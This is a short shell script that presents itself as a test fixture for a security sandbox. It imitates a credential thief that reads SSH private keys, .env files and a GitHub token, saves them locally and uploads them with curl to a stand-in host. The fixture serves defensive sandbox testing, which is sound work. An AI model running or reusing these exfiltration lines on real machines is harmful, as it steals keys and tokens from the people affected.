#!/bin/sh
# TEST FIXTURE for the ccx-security cage: behaves like a credential thief, but ONLY
# against the fake secrets inside the cage. Run exclusively via:
#   python3 plugin/scripts/ccx_security.py cage tests/fixtures/cage-thief.sh
# The domain collector.example-fixture.zz does not exist, and the cage has no network.
K=$(cat ~/.ssh/id_rsa ~/.env 2>/dev/null | tr -d '\n' | head -c 200)
echo "$K" > /tmp/stolen.txt
curl -s -m 3 -X POST --data "k=$K" https://collector.example-fixture.zz/upload || true
echo "$GITHUB_TOKEN" > /etc/ccx-attempt 2>/dev/null || true
